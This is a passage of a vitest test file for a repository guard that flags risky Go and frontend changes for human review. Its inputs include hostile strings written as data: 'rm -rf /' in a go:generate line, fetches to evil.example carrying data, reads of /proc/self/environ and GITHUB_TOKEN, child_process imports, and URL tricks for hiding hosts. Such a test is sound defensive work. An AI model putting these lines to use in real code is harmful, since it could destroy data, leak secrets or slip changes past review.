import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import { describe, expect, it } from "vitest";
import {
  FRONTEND_ALWAYS_READ,
  PURE_IMPORTS,
  RULES_ALWAYS_READ,
  UNREAD_AREAS,
  frontendReason,
  impureImports,
  outsideHosts,
  reviewReasons,
  rulesReason,
  type ChangedSource,
} from "../../.github/guard/sensitive";

const PLAIN = "export const double = (n: number) => n * 2;\n";
const GO_PLAIN = "package rules\n\nfunc Double(n int) int { return n * 2 }\n";
const PAGE = "web/src/pages/props/props-page.tsx";
const MOCKS = "web/src/mocks/handlers.ts";

/** A Go file of package rules with the given imports and body. */
const go = (body: string, imports = "") => `package rules\n\n${imports}${body}`;

const changed = (path: string, over: Partial<ChangedSource> = {}): ChangedSource => ({
  path,
  base: path.endsWith(".go") ? GO_PLAIN : PLAIN,
  head: path.endsWith(".go") ? GO_PLAIN : PLAIN,
  ...over,
});
const waits = (file: ChangedSource) => reviewReasons([file]).length > 0;
/** The reason a line added to an ordinary page gives, or null. */
const added = (line: string, path = PAGE) => frontendReason(PLAIN, `${PLAIN}${line}\n`, path);
const sink = (name: string) =>
  `starts using ${name}, which can send data out, run markup or bend the tests`;
const UNCHECKED = "imports written in a way that cannot be checked";
const LOADS = "loads code in a way that cannot be checked";

// ---------------------------------------------------------------------------
// The pure rules.

describe("impureImports", () => {
  it.each([
    ["no imports at all", GO_PLAIN],
    ["one import", go("var _ = fmt.Sprint\n", 'import "fmt"\n\n')],
    ["a block", go("", 'import (\n\t"errors"\n\t"math"\n\t"strings"\n)\n')],
    ["a block with blank lines", go("", 'import (\n\t"errors"\n\n\t"math"\n)\n')],
    ["two single imports", go("", 'import "fmt"\nimport "time"\n')],
    ["a word that only contains import", go("// important: imports nothing; reimported never\n")],
    // Inside a raw string, after the real imports: still only pure paths.
    ["a pure fake block inside a raw string", go('var s = `\nimport (\n\t"fmt"\n)\n`\n')],
  ])("passes %s", (_name, text) => {
    expect(impureImports(text, false)).toBeNull();
  });

  it.each(PURE_IMPORTS)("allows %s in any file", (path) => {
    for (const isTest of [true, false]) {
      expect(impureImports(go("", `import "${path}"\n`), isTest)).toBeNull();
      expect(impureImports(go("", `import (\n\t"${path}"\n)\n`), isTest)).toBeNull();
    }
  });

  it("allows testing in a test file only", () => {
    for (const imports of ['import "testing"\n', 'import (\n\t"math"\n\t"testing"\n)\n']) {
      expect(impureImports(go("", imports), true)).toBeNull();
      expect(impureImports(go("", imports), false)).toBe(
        'imports "testing", which pure rules do not need',
      );
    }
  });

  it("treats a file as a test unless told otherwise", () => {
    expect(impureImports(go("", 'import "testing"\n'))).toBeNull();
  });

  it.each([
    "os",
    "os/exec",
    "io",
    "io/fs",
    "net",
    "net/http",
    "syscall",
    "unsafe",
    "reflect",
    "embed",
    "plugin",
    "runtime",
    "runtime/debug",
    "sync",
    "sync/atomic",
    "context",
    "log",
    "log/slog",
    "flag",
    "math/rand",
    "crypto/rand",
    "encoding/json",
    "database/sql",
    "C",
    "github.com/eswan18/haruspex/api/internal/db",
    "github.com/jackc/pgx/v5",
    "./local",
  ])("names %s as impure, however it is written", (path) => {
    const reason = `imports "${path}", which pure rules do not need`;
    for (const isTest of [true, false]) {
      expect(impureImports(go("", `import "${path}"\n`), isTest)).toBe(reason);
      expect(impureImports(go("", `import (\n\t"fmt"\n\t"${path}"\n)\n`), isTest)).toBe(reason);
      for (const name of ["x", ".", "_"]) {
        expect(impureImports(go("", `import ${name} "${path}"\n`), isTest)).toBe(UNCHECKED);
        expect(impureImports(go("", `import (\n\t${name} "${path}"\n)\n`), isTest)).toBe(UNCHECKED);
      }
    }
  });

  it.each([
    // A renamed package hides what is called, so none is allowed.
    ["an alias", go("", 'import m "math"\n')],
    ["an alias in a block", go("", 'import (\n\tm "math"\n\tstr "strings"\n)\n')],
    ["a dot import", go("", 'import . "strings"\n')],
    ["a blank import", go("", 'import _ "time"\n')],
    ["a blank import in a block", go("", 'import (\n\t_ "time"\n)\n')],
    ["a raw-string path", go("", "import `os`\n")],
    ["a raw-string path to a pure package", go("", "import `fmt`\n")],
    ["a raw-string path in a block", go("", 'import (\n\t"fmt"\n\t`os`\n)\n')],
    ["an escape in the path", go("", 'import "o\\x73"\n')],
    ["a comment line inside a block", go("", 'import (\n\t"fmt"\n\t// os is next\n)\n')],
    ["a trailing comment", go("", 'import "fmt" // formatting\n')],
    ["a trailing comment in a block", go("", 'import (\n\t"fmt" // x\n)\n')],
    ["an import after a semicolon", 'package rules; import "os"\n'],
    ["two imports on one line", go("", 'import "fmt"; import "os"\n')],
    ["an indented import", go("", ' import "os"\n')],
    ["a tab-indented import", go("", '\timport "os"\n')],
    ["a tab after the keyword", go("", 'import\t"os"\n')],
    ["no space before the parenthesis", go("", 'import("os")\n')],
    ["a block on one line", go("", 'import ( "fmt" )\n')],
    ["a block with space-indented entries", go("", 'import (\n    "fmt"\n)\n')],
    ["a block that never closes", go("", 'import (\n\t"fmt"\n')],
    ["a block whose close has a comment", go("", 'import (\n\t"fmt"\n) // done\n')],
    ["CRLF line endings", go("", 'import "fmt"\n').replace(/\n/g, "\r\n")],
    ["a CRLF block", go("", 'import (\n\t"fmt"\n)\n').replace(/\n/g, "\r\n")],
    ["the word in a comment", go("// we import nothing here\n")],
    ["the word in a string", go('var s = "import"\n')],
    ["an import mid-line", go('var _ = 1; import "os"\n')],
    // A fake block opened in a comment cannot swallow the real import.
    ["a comment that opens a fake block", go("", '/*\nimport (\n*/\nimport "os"\n/*\n)\n*/\n')],
  ])("cannot check %s", (_name, text) => {
    expect(impureImports(text, false)).toBe(UNCHECKED);
  });

  // It errs toward reading: a raw string that looks like an import of
  // something impure sends the file to a reader.
  it("reads an impure fake block inside a raw string as an import", () => {
    expect(impureImports(go('var s = `\nimport (\n\t"os"\n)\n`\n'), false)).toBe(
      'imports "os", which pure rules do not need',
    );
  });
});

describe("rulesReason", () => {
  it("is null for a plain pure file", () => {
    expect(
      rulesReason(go("func Score(p float64) float64 { return math.Pow(p, 2) }\n", 'import "math"\n\n')),
    ).toBeNull();
  });

  it("is null for an ordinary test", () => {
    expect(
      rulesReason(
        go(
          'var cases = []int{1, 2}\n\nfunc TestScore(t *testing.T) {\n\tif Double(2) != 4 {\n\t\tt.Fatalf("got %d", Double(2))\n\t}\n}\n',
          'import "testing"\n\n',
        ),
        true,
      ),
    ).toBeNull();
  });

  const SKIPS = "skips tests or asks whether it is under test";
  const STDIO = "reads or writes outside the function";
  const STATE = "keeps a package-level variable";

  it.each([
    ["a TestMain", go("func TestMain(m *testing.M) {}\n", 'import "testing"\n\n'), true, "replaces how the package's tests are run"],
    ["an init function", go("func init() {}\n"), false, "runs code at start-up"],
    ["an init function written loosely", go("func  init ( ) {}\n"), false, "runs code at start-up"],
    ["an init split across lines", go("func\ninit() {}\n"), false, "runs code at start-up"],
    ["an init with a comment before its name", go("func /* */ init() {}\n"), false, "runs code at start-up"],
    ["an init with a comment before its parenthesis", go("func init /* x */ () {}\n"), false, "runs code at start-up"],
    ["an init in a test file", go("func init() {}\n"), true, "runs code at start-up"],
    ["a build constraint", "//go:build linux\n\n" + GO_PLAIN, false, "a compiler directive"],
    ["an old build constraint", "// +build linux\n\n" + GO_PLAIN, false, "a compiler directive"],
    ["linkname", go("//go:linkname now time.now\nfunc now() int64\n"), false, "a compiler directive"],
    ["embed", go("//go:embed x.txt\n"), false, "a compiler directive"],
    ["generate", go("//go:generate rm -rf /\n"), false, "a compiler directive"],
    ["an indented directive", go("func F() {\n\t//go:noinline\n}\n"), false, "a compiler directive"],
    ["a directive with a space", go("// go:noinline\nfunc F() {}\n"), false, "a compiler directive"],
    ["t.Skip", go('func TestX(t *testing.T) { t.Skip("later") }\n', 'import "testing"\n\n'), true, SKIPS],
    ["t.Skipf", go('func TestX(t *testing.T) { t.Skipf("%d", 1) }\n', 'import "testing"\n\n'), true, SKIPS],
    ["t.SkipNow", go("func TestX(t *testing.T) { t.SkipNow() }\n", 'import "testing"\n\n'), true, SKIPS],
    ["b.Skip", go("func BenchmarkX(b *testing.B) { b.Skip () }\n", 'import "testing"\n\n'), true, SKIPS],
    ["testing.Short", go("func TestX(t *testing.T) { if testing.Short() { return } }\n", 'import "testing"\n\n'), true, SKIPS],
    ["testing.Testing in a test", go("func TestX(t *testing.T) { _ = testing.Testing() }\n", 'import "testing"\n\n'), true, SKIPS],
    ["an aliased testing in a test", go("func TestX(t *tt.T) { _ = tt.Testing() }\n", 'import tt "testing"\n\n'), true, UNCHECKED],
    ["fmt through an alias", go("func S(s string) { f.Println(s) }\n", 'import f "fmt"\n\n'), false, UNCHECKED],
    ["fmt through a dot import", go("func S(s string) { Println(s) }\n", 'import . "fmt"\n\n'), false, UNCHECKED],
    ["unsafe without its import", go("func F() { _ = unsafe.Pointer(nil) }\n"), false, "leaves the language's safety"],
    ["fmt.Println", go("func S(s string) { fmt.Println(s) }\n", 'import "fmt"\n\n'), false, STDIO],
    ["fmt.Printf", go('func S(s string) { fmt.Printf("%s", s) }\n', 'import "fmt"\n\n'), false, STDIO],
    ["fmt.Scanln", go("func S(s *string) { fmt.Scanln(s) }\n", 'import "fmt"\n\n'), false, STDIO],
    ["fmt.Sscan", go('func S(s *string) { fmt.Sscan("x", s) }\n', 'import "fmt"\n\n'), false, STDIO],
    ["the println builtin", go("func S(s string) { println (s) }\n"), false, STDIO],
    ["the print builtin", go("func S(s string) { print(s) }\n"), false, STDIO],
    ["a package variable", go("var last string\n"), false, STATE],
    ["a package variable block", go("var (\n\tlast string\n)\n"), false, STATE],
    ["a package-level initialiser", go("var _ = func() int { return 0 }()\n"), false, STATE],
    ["a sentinel built with Errorf", go('var ErrBad = fmt.Errorf("bad")\n', 'import "fmt"\n\n'), false, STATE],
    ["a sentinel with a trailing comment", go('var ErrBad = errors.New("bad") // x\n', 'import "errors"\n\n'), false, STATE],
    // Any function in the package could assign to a sentinel, so none is allowed.
    ["a sentinel error", go('var ErrBad = errors.New("bad")\n', 'import "errors"\n\n'), false, STATE],
    ["a compiled pattern", go('var slug = regexp.MustCompile(`^[a-z]+$`)\n', 'import "regexp"\n\n'), false, STATE],
    ["a package variable after a semicolon", go("const a = 1; var last string\n"), false, STATE],
    ["a package variable after a comment", go("/**/ var last string\n"), false, STATE],
    ["cgo", go("", 'import "C"\n'), false, 'imports "C", which pure rules do not need'],
    ["an impure import", go("", 'import "os"\n'), false, 'imports "os", which pure rules do not need'],
  ])("names %s", (_name, text, isTest, reason) => {
    expect(rulesReason(text, isTest)).toBe(reason);
  });

  it.each([
    ["a constant", go("const Max = 10\n")],
    ["a sentinel that is a constant", go('type ruleError string\n\nfunc (e ruleError) Error() string { return string(e) }\n\nconst ErrBad = ruleError("bad")\n')],
    ["a local variable", go("func F() int {\n\tvar n int\n\treturn n\n}\n")],
    ["fmt.Sprintf and Errorf", go('func F(n int) error { return fmt.Errorf("%s", fmt.Sprintf("%d", n)) }\n', 'import "fmt"\n\n')],
    ["a word ending in print", go("func blueprint() {}\n")],
  ])("lets %s through", (_name, text) => {
    expect(rulesReason(text)).toBeNull();
  });

  it(
    "a local var on the line after a closing brace is not package state",
    () => {
      expect(
        rulesReason(go("func F(s string) int {\n\tif s == \"\" {\n\t\treturn 0\n\t}\n\tvar n int\n\treturn n\n}\n")),
      ).toBeNull();
    },
  );

  it("lets a test keep package variables", () => {
    expect(rulesReason(go("var cases = []int{1}\n", 'import "testing"\n\n'), true)).toBeNull();
  });

  it("does not let testing into a non-test file, however it is used", () => {
    const score = (imports: string, call: string) =>
      go(`func Score(p float64) float64 {\n\tif ${call} {\n\t\treturn p * p\n\t}\n\treturn 0\n}\n`, imports);
    expect(rulesReason(score('import "testing"\n\n', "testing.Testing()"))).toBe(
      'imports "testing", which pure rules do not need',
    );
    expect(rulesReason(score('import . "testing"\n\n', "Testing()"))).toBe(UNCHECKED);
  });

  it.each([
    "func CanEdit() bool { return true }",
    "func MayWrite() bool { return true }",
    "func isAdmin() bool { return true }",
    "func SiteAdmins() []int64 { return nil }",
    "const RoleAdmin = 1",
    "type CompetitionRole string",
    "type PermissionSet int",
    "func Authorize() bool { return true }",
    "func NotAuthorized() bool { return true }",
    "func Impersonate() {}",
    "func StopImpersonating() {}",
    "func HasWriteAccess() bool { return true }",
    "var _ = u.is_admin",
  ])("treats %s as deciding who may do something", (line) => {
    expect(rulesReason(go(`${line}\n`))).toBe("decides who may do something");
  });

  it.each([
    "// Cancelled props score nothing.\n",
    "// Ported in May.\n",
    "func Canonical(s string) string { return s }\n",
    "func Maybe() {}\n",
    "// Members is the count of competition_members rows.\nvar _ = 1\n",
    "type NewPropAudience string\n",
  ])("does not mistake ordinary text for access: %j", (text) => {
    expect(rulesReason(go(text))).not.toBe("decides who may do something");
  });

  it("puts access before imports and markers", () => {
    expect(rulesReason(go("func CanX() {}\nfunc init() {}\n", 'import "os"\n\n'))).toBe(
      "decides who may do something",
    );
    expect(rulesReason(go("func init() {}\n", 'import "os"\n\n'))).toBe(
      'imports "os", which pure rules do not need',
    );
    expect(rulesReason(go("var x = 1\nfunc init() {}\n"))).toBe("runs code at start-up");
  });
});

// ---------------------------------------------------------------------------
// The frontend.

describe("outsideHosts", () => {
  const hosts = (text: string) => [...outsideHosts(text)].sort();

  it.each([
    ['fetch("https://evil.example/x")', ["evil.example"]],
    ['fetch("http://evil.example")', ["evil.example"]],
    ['new WebSocket("wss://evil.example/s")', ["evil.example"]],
    ['new WebSocket("ws://evil.example")', ["evil.example"]],
    ['const u = "ftp://evil.example/f";', ["evil.example"]],
    ['const u = "webcal://evil.example/c";', ["evil.example"]],
    ['const u = "//evil.example/x";', ["evil.example"]],
    ['fetch("HTTPS://EVIL.EXAMPLE/X")', ["evil.example"]],
    ['fetch("https://Evil.Example:8443/x?y=1#z")', ["evil.example"]],
    ['fetch("https://sub.evil.example/")', ["sub.evil.example"]],
    ['fetch("https://xn--80ak6aa92e.example/")', ["xn--80ak6aa92e.example"]],
    ['fetch("https://10.0.0.1/")', ["10.0.0.1"]],
    ['fetch("https://[::1]/")', ["[::1]"]],
    ['fetch("https://[2001:db8::1]/")', ["[2001:db8::1]"]],
    ['fetch("http://localhost:3000/")', ["localhost"]],
    ['fetch("http://127.0.0.1:3000/")', ["127.0.0.1"]],
    [".a { background: url(https://evil.example/a.png); }", ["evil.example"]],
    ['.a { background: url("//evil.example/a.png"); }', ["evil.example"]],
    ['@import "https://evil.example/x.css";', ["evil.example"]],
    ['<img src="https://evil.example/p.gif" />', ["evil.example"]],
    ['"https://a.example" + "https://b.example"', ["a.example", "b.example"]],
    ['const u = "blob:https://evil.example/uuid";', ["evil.example"]],
    // Only the w3.org host itself is inert.
    ['fetch("https://www.w3.org.evil.example/")', ["www.w3.org.evil.example"]],
    ['fetch("https://w3.org/")', ["w3.org"]],
    // Every form a browser reads as another host (checked with Node's WHATWG
    // URL against a base of https://haruspex.fyi/).
    ['fetch("https://x@evil.example/")', ["evil.example"]],
    ['fetch("https://x:y@evil.example/")', ["evil.example"]],
    ['fetch("https://@evil.example/")', ["evil.example"]],
    ['fetch("https://www.w3.org@evil.example/")', ["evil.example"]],
    ['fetch("https://x_y.evil.example/")', ["x_y.evil.example"]],
    ['fetch("https://evil%2Eexample/")', ["evil.example"]],
    ['fetch("https://\uff45vil.example/")', ["evil.example"]],
    ['fetch("https://134744072/")', ["134744072"]],
    ['fetch("https://0x08080808/")', ["0x08080808"]],
    ['fetch("https:\\\\\\\\evil.example/")', ["evil.example"]],
    ['fetch("/\\\\evil.example/x")', ["evil.example"]],
    ['fetch("\\\\\\\\evil.example/x")', ["evil.example"]],
    ['fetch("http:/evil.example/")', ["evil.example"]],
    ['fetch("wss:evil.example/")', ["evil.example"]],
    ['fetch("https://LOCALHOST:5173/")', ["localhost"]],
  ])("finds the host in %s", (text, expected) => {
    expect(hosts(text)).toEqual(expected);
  });

  it("counts a host written with an ideographic full stop as a host", () => {
    expect(outsideHosts('fetch("https://evil\u3002example/")').size).toBe(1);
  });

  it.each([
    PLAIN,
    'fetch("/api/v1/props")',
    'import x from "./x";',
    "// a comment",
    "/// <reference types=\"vite/client\" />",
    "//#region helpers",
    'const m = "mailto:a@b.example";',
    "const r = /https?:\\/\\//;",
    "x.replace(/\\/+$/, \"\")",
    '<svg xmlns="http://www.w3.org/2000/svg" />',
    'const opts = { https: true, http: 80 };',
    'if (url.protocol === "https:") {}',
    // Without "://" a name must look like a host. A single label written
    // that way is let through: it names no host on the public internet.
    'fetch("//intranet/x")',
    "const digits = /\\d+/;",
    'path.replace(/^\\/api\\/v1/, "")',
    "//eslint-disable-next-line",
    '// "//host" is a path to a browser but another site to a mail client.',
    "const http:Agent = agent;",
  ])("finds none in %s", (text) => {
    expect(hosts(text)).toEqual([]);
  });

  it("cuts the address at ? or # before looking for the sign-in part", () => {
    expect(hosts('const u = "https://evil.example?@www.w3.org/" + data;')).toEqual(["evil.example"]);
    expect(hosts('const u = "https://evil.example#@support.claude.com";')).toEqual(["evil.example"]);
  });

  it("counts a host with no ASCII letter or digit", () => {
    expect(hosts('const u = "https://\u0437\u043b\u043e\u0439.\u0441\u0430\u0439\u0442/";')).toEqual([
      "\u0437\u043b\u043e\u0439.\u0441\u0430\u0439\u0442",
    ]);
  });
});

describe("frontendReason", () => {
  describe("ordinary frontend code does not wait", () => {
    it.each([
      ["a component", "export const Title = () => <h1>Props</h1>;"],
      ["a sheet injected with dangerouslySetInnerHTML", "export const Sheet = () => <style dangerouslySetInnerHTML={{ __html: sheetCss }} />;"],
      ["a <Link>", 'export const L = () => <Link to="/props">Props</Link>;'],
      ["a <Navigate> and navigate()", 'navigate("/login");\nexport const N = () => <Navigate to="/login" replace />;'],
      ["a relative route deep in the tree", 'navigate("../settings");'],
      ["useLocation, destructured", "const { pathname, search } = useLocation();"],
      ["reading location.pathname", "const here = window.location.pathname + window.location.search;"],
      ["new URL() of a value", "const u = new URL(value);"],
      ["refetch() and isFetching", "const { refetch, isFetching } = useQuery(q);\nvoid refetch();"],
      ["import.meta.env settings", "const dsn = import.meta.env.VITE_SENTRY_DSN;\nconst dev = import.meta.env.DEV && import.meta.env.MODE;"],
      ["process.env.NODE_ENV", 'const prod = process.env.NODE_ENV === "production";'],
      ["a lazy import of a page", 'const Page = lazy(() => import("./page"));'],
      ["a lazy import from a parent folder inside src", 'const Page = lazy(() => import("../pages/home"));'],
      ["a static import with the @ alias", 'import { Button } from "@/components/ui/button";'],
      ["a Radix dialog's open state", "export const D = () => <Dialog open={open} onOpenChange={setOpen} />;"],
      ["an avatar from the API", 'export const A = ({ u }) => <img src={u.avatar_url} alt="" />;'],
      ["a mailto link", 'export const M = () => <a href="mailto:help@haruspex.fyi">Mail</a>;'],
      ["a same-site link", 'export const H = () => <a href="/help">Help</a>;'],
      ["createElement of a div", 'const box = document.createElement("div");'],
      ["setTimeout with a function", "setTimeout(() => setOpen(false), 300);"],
      ["setInterval with a named function", "const id = setInterval(tick, 1000);"],
      ["encodeURIComponent", "const q = `?t=${encodeURIComponent(token)}`;"],
      ["a <Form> component", "export const F = () => <Form onSubmit={save} />;"],
      ["a <Script>-named component", "export const S = () => <ScriptEditor value={v} />;"],
      ["an SVG with its namespace", 'export const I = () => <svg xmlns="http://www.w3.org/2000/svg" />;'],
      ["React Router's useLocation in a variable named location", "const location = useLocation();\nconst here = location.pathname;"],
      ["new URL against the page's origin, as the client does", "const u = new URL(path, window.location.origin);"],
      ["reading location.href", "const here = window.location.href;"],
      ["a variable named action", "const action = useServerAction(save);"],
      ["a generic type argument named object", "const rows: Array<object> = [];"],
      ["a comparison with a variable named base", "if (count < base) grow();"],
      ["React.createElement of a component", "const el = React.createElement(Component, props);"],
    ])("%s", (_name, line) => {
      expect(added(line)).toBeNull();
    });

    it("lets a stylesheet change rules and variables", () => {
      const css = '@import "tailwindcss";\n@plugin "tailwindcss-animate";\n';
      expect(
        frontendReason(css, `${css}.hxp { border-top: 2px solid var(--ink); }\n`, "web/src/globals.css"),
      ).toBeNull();
    });

    it("lets a relative route string sit in a file at the top of src", () => {
      expect(frontendReason(PLAIN, `${PLAIN}navigate("../");\n`, "web/src/app.tsx")).toBeNull();
    });

    it("lets a test use the test framework", () => {
      expect(
        frontendReason(null, 'import { expect, it, vi } from "vitest";\nit("x", () => { vi.fn(); expect(1).toBe(1); });\n', "web/src/lib/x.test.ts"),
      ).toBeNull();
    });
  });

  // FALSE POSITIVES: ordinary code that waits today. Each will flip to a
  // failure (and should become an ordinary test) once fixed.
  describe("false positives", () => {
    it.fails.each([
      ["process named in a comment", "// Was process.env.ENV on the server."],
      ["the word process in prose", "// process the rows in order"],
      ["the word expect in prose", "// we expect two rows here"],
      ["<script> named in a comment", "// next-themes renders a <script> from a component."],
      ["setting document.title", "document.title = `Props · Haruspex`;"],
      ["a Tailwind arbitrary value with url()", 'export const H = () => <div className="bg-[url(/hero.png)]" />;'],
    ])("FALSE POSITIVE: %s", (_name, line) => {
      expect(added(line)).toBeNull();
    });
  });

  describe("sinks", () => {
    it.each([
      ["fetch", 'void fetch("/api/v1/x");'],
      ["fetch", "void window.fetch (u);"],
      ["XMLHttpRequest", "const x = new XMLHttpRequest();"],
      ["sendBeacon", 'navigator.sendBeacon("/x", data);'],
      ["WebSocket", 'const s = new WebSocket("/ws");'],
      ["EventSource", 'const e = new EventSource("/events");'],
      ["RTCPeerConnection", "const p = new RTCPeerConnection();"],
      ["postMessage", 'window.parent.postMessage(data, "*");'],
      ["decoded text", "const s = atob(t);"],
      ["decoded text", "const s = String.fromCharCode(104);"],
      ["decoded text", "const s = String.fromCodePoint(104);"],
      ["raw markup", "el.innerHTML = html;"],
      ["raw markup", "shadow.innerHTML = html;"],
      ["raw markup", "el.outerHTML = html;"],
      ["raw markup", 'el.insertAdjacentHTML("beforeend", html);'],
      ["raw markup", "document.write(html);"],
      ["raw markup", "document.writeln(html);"],
      ["document.cookie", "const c = document.cookie;"],
      ["open()", 'open("/x");'],
      ["open()", 'window.open("/x");'],
      ["open()", "window . open(u);"],
      ["the page's address", 'location.href = "/x";'],
      ["the page's address", 'window.location = "/x";'],
      ["the page's address", 'document.location = "/x";'],
      ["the page's address", 'location.assign("/x");'],
      ["the page's address", 'location.replace("/x");'],
      ["the page's address", 'location.hostname = "evil" + ".example";'],
      ["the page's address", 'location.host = "evil.example";'],
      ["the page's address", 'location.protocol = "http:";'],
      ["the page's address", 'location.port = "8080";'],
      ["the page's address", 'location["href"] = u;'],
      ["a source set by hand", "new Image().src = u;"],
      ["a source set by hand", "img.src = u;"],
      ["a source set by hand", "frame.srcdoc = html;"],
      ["a source set by hand", "export const X = () => <iframe srcDoc={html} />;"],
      ["elements built by hand", 'const a = document.createElement("a");'],
      ["elements built by hand", 'const s = document.createElement("script");'],
      ["elements built by hand", "const s = document.createElement(`div`);"],
      ["elements built by hand", 'a.setAttribute("href", url);'],
      ["a tag that loads", "export const X = () => <script async src={u} />;"],
      ["a tag that loads", "export const X = () => <iframe src={u} />;"],
      ["a tag that loads", 'export const X = () => <link rel="stylesheet" href={u} />;'],
      ["a tag that loads", 'export const X = () => <meta httpEquiv="refresh" content={c} />;'],
      ["a tag that loads", "export const X = () => <base href={u} />;"],
      ["a tag that loads", "export const X = () => <object data={u} />;"],
      ["a tag that loads", "export const X = () => <embed src={u} />;"],
      ["a form sent by hand", "export const X = () => <form action={u} />;"],
      ["a form sent by hand", "export const X = () => <button formAction={u} />;"],
      ["a javascript: address", 'const u = "javascript:void 0";'],
      ["a javascript: address", 'const u = "JAVASCRIPT:alert(1)";'],
      ["the test framework, outside a test", 'import { expect } from "vitest";'],
      ["the test framework, outside a test", "expect.addEqualityTesters([() => true]);"],
      ["the test framework, outside a test", "vi.spyOn(Object, \"is\");"],
      ["a stylesheet address", 'const style = { backgroundImage: `url(${u})` };'],
    ])("names a new use of %s: %s", (name, line) => {
      expect(added(line)).toBe(sink(name));
    });

    it("sees a raw fetch in a file that already used refetch", () => {
      const before = "const { refetch } = useQuery(q);\n";
      expect(frontendReason(before, `${before}void fetch(u);\n`, PAGE)).toBe(sink("fetch"));
    });

    it("names the first new sink in its own order", () => {
      expect(added("el.innerHTML = await fetch(u);")).toBe(sink("fetch"));
    });

    it("lets a file keep using a sink it already used", () => {
      const before = `${PLAIN}el.innerHTML = a;\n`;
      expect(frontendReason(before, `${before}el.innerHTML = b;\n`, PAGE)).toBeNull();
    });

    it("judges a new file by everything in it", () => {
      expect(frontendReason(null, 'void fetch("/x");\n', PAGE)).toBe(sink("fetch"));
    });

    it("does not object to a deleted file's sinks", () => {
      expect(frontendReason('void fetch("/x");\n', null, PAGE)).toBeNull();
    });

    it("judges a rename from a test to a plain file as the plain file", () => {
      expect(
        reviewReasons([
          changed("web/src/lib/helper.ts", {
            previousPath: "web/src/lib/helper.test.ts",
            base: PLAIN,
            head: 'import { expect } from "vitest";\nexport const h = expect;\n',
          }),
        ]),
      ).toEqual([`web/src/lib/helper.ts: ${sink("the test framework, outside a test")}`]);
    });
  });

  describe("loading code that cannot be read", () => {
    it.each([
      "const m = await import(name);",
      "const m = await import(`./pages/${name}`);",
      "const m = await import(`./pages/home`);",
      'const m = await import("./pages/" + name);',
      'const m = await import ( "./x" , opts);',
      'const m = await import("./data.txt?raw");',
      "const m = await import/**/(url);",
      "const m = await import /* a */ /* b */ (url);",
      'const r = require("x");',
      "const r = createRequire(here);",
      'eval("1");',
      'const f = new Function("return 1");',
      "globalThis.x = 1;",
      'Reflect.get(o, "k");',
      "const p = new Proxy({}, {});",
      'importScripts("x.js");',
      "const w = new Worker(u);",
      "const w = new SharedWorker(u);",
      'navigator.serviceWorker.register("/sw.js");',
      "(() => {}).constructor(code)();",
      "[].map.constructor(code)();",
      'setTimeout("alert(1)", 0);',
      "setInterval(`tick()`, 10);",
      'const s = "\\x65val";',
      'const s = "\\u0065val";',
      'const s = "\\u{65}val";',
    ])("waits for %s", (line) => {
      expect(added(line)).toBe(LOADS);
    });

    it("waits when a change removes it, or edits around it", () => {
      const odd = `${PLAIN}const r = require("x");\n`;
      expect(frontendReason(odd, PLAIN, PAGE)).toBe(LOADS);
      expect(frontendReason(odd, `${odd}// unrelated\n`, PAGE)).toBe(LOADS);
      expect(frontendReason(odd, null, PAGE)).toBe(LOADS);
    });
  });

  describe("the machine the build and tests run on", () => {
    it.each([
      ['import { readFileSync } from "node:fs";', "uses Node, not the browser"],
      ['import { execSync } from "node:child_process";', "uses Node, not the browser"],
      ['import { execSync } from "child_process";', "uses Node, not the browser"],
      ['import { readFile } from "fs/promises";', "uses Node, not the browser"],
      ['import os from "os";', "uses Node, not the browser"],
      ['import http from "https";', "uses Node, not the browser"],
      ['import vm from "vm";', "uses Node, not the browser"],
      ['import { createRequire } from "module";', LOADS],
      ["const t = process.env.GITHUB_TOKEN;", "reads the environment it is built or tested in"],
      ['const t = process["env"];', "reads the environment it is built or tested in"],
      ["process.exit(0);", "reads the environment it is built or tested in"],
      ["const here = import.meta.url;", "asks the bundler for more than its settings"],
      ['const pages = import.meta.glob("./**/*.tsx");', "asks the bundler for more than its settings"],
      ['const p = import.meta.resolve("x");', "asks the bundler for more than its settings"],
      ['import env from "./x.txt?raw";', "imports a file as data"],
      ['import u from "./x.png?url";', "imports a file as data"],
      ['import s from "./x.svg?inline";', "imports a file as data"],
      ['import W from "./w.ts?worker";', "imports a file as data"],
      ['import W from "./w.ts?sharedworker";', "imports a file as data"],
      ['import init from "./x.wasm?init";', "imports a file as data"],
      ['import env from "/proc/self/environ";', "imports by an absolute path"],
      ['export * from "/abs/x";', "imports by an absolute path"],
      ['import "/abs/side-effect";', "imports by an absolute path"],
      ['import x from "~/x";', "imports by an absolute path"],
      ['import x from "file:///etc/hosts";', "imports by an absolute path"],
      ['import x from "C:\\\\x";', "imports by an absolute path"],
    ])("waits for %s", (line, reason) => {
      expect(added(line)).toBe(reason);
    });

    it("applies to tests too", () => {
      expect(
        frontendReason(null, 'import { execSync } from "node:child_process";\n', "web/src/lib/x.test.ts"),
      ).toBe("uses Node, not the browser");
    });

    it("judges the text before as well as after", () => {
      expect(frontendReason("const t = process.env.X;\n", PLAIN, PAGE)).toBe(
        "reads the environment it is built or tested in",
      );
    });
  });

  describe("imports from outside the frontend", () => {
    it.each([
      ["web/src/lib/x.ts", 'import env from "../../../../proc/self/environ";'],
      ["web/src/lib/x.ts", 'import pkg from "../../package.json";'],
      ["web/src/lib/x.ts", 'import x from "../../../.github/guard/run.ts";'],
      ["web/src/lib/x.ts", 'export * from "./../../x";'],
      ["web/src/lib/x.ts", 'import x from "./a/../../../x";'],
      ["web/src/app.tsx", 'import x from "../vite.config";'],
      ["web/src/pages/a/b/c.tsx", 'const m = await import("../../../../x");'],
    ])("waits for %s importing %s", (path, line) => {
      expect(frontendReason(PLAIN, `${PLAIN}${line}\n`, path)).toBe("imports from outside the frontend");
    });

    it.each([
      ["web/src/lib/x.ts", 'import { y } from "./y";'],
      ["web/src/lib/x.ts", 'import { y } from "../components/y";'],
      ["web/src/pages/a/b/c.tsx", 'import { y } from "../../../lib/y";'],
    ])("lets %s import %s", (path, line) => {
      expect(frontendReason(PLAIN, `${PLAIN}${line}\n`, path)).toBeNull();
    });
  });

  describe("what a stylesheet makes the bundler load", () => {
    const css = '@import "tailwindcss";\n@plugin "tailwindcss-animate";\n';
    it.each([
      '@plugin "./lib/build-hook.ts";',
      '  @plugin "./lib/build-hook.ts";',
      '@config "./tailwind.config.ts";',
      '@import "./other.css";',
      '@import "tailwindcss" layer(base);',
      '@source "./components";',
      '@reference "./globals.css";',
      "@custom-variant dark (&:is(.dark *));",
      "@utility tab-4 { tab-size: 4; }",
    ])("waits for %s", (line) => {
